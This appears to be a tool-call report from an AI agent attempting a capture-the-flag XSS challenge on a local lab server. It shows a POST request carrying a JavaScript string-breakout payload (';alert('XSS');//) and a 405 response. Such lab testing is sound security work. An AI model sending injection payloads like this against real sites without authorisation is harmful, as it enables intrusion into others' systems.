# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-4
- **Identifier**: post_form_urlencoded
- **Call ID**: 3KYUdoAqqNCWr8UQxWFJE1xwzu1

## Parameters

Parameter generation took **9.01s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "post_form_urlencoded",
  "params": {
    "url": "http://127.0.0.1:32801/page",
    "method": "POST",
    "post-params": "name=';alert('XSS');//",
    "content-type": "application/x-www-form-urlencoded",
    "keyword": "XSS",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes"
  },
  "call_expectations": "~3s, success when response differs from TypeError page - ideally shows alert('XSS') executed or flag returned; failure if same TypeError means POST path is identical to GET"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
keyword: XSS
method: POST
post-params: name=';alert('XSS');//
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32801/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32801/page)
[info] request packet (284 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32801
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 40

name=%27%3Balert%28%27XSS%27%29%3B%2F%2F
[info] remote 127.0.0.1:32801 is open
[info] dns: 213ns, connect: 1.254558ms, server: 1.52049ms, total: 3.755664ms
[info] response: HTTP/1.0 405 METHOD NOT ALLOWED (body size: 178)
[info] request packet [size:284] saved to /home/djx/yakit-projects/temp/http-request-2349221628.txt
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-556576565.txt
[info] response packet (376 bytes):
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 15:54:56 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

[info] searching keyword pattern: XSS
``````````

## STDERR

(empty)
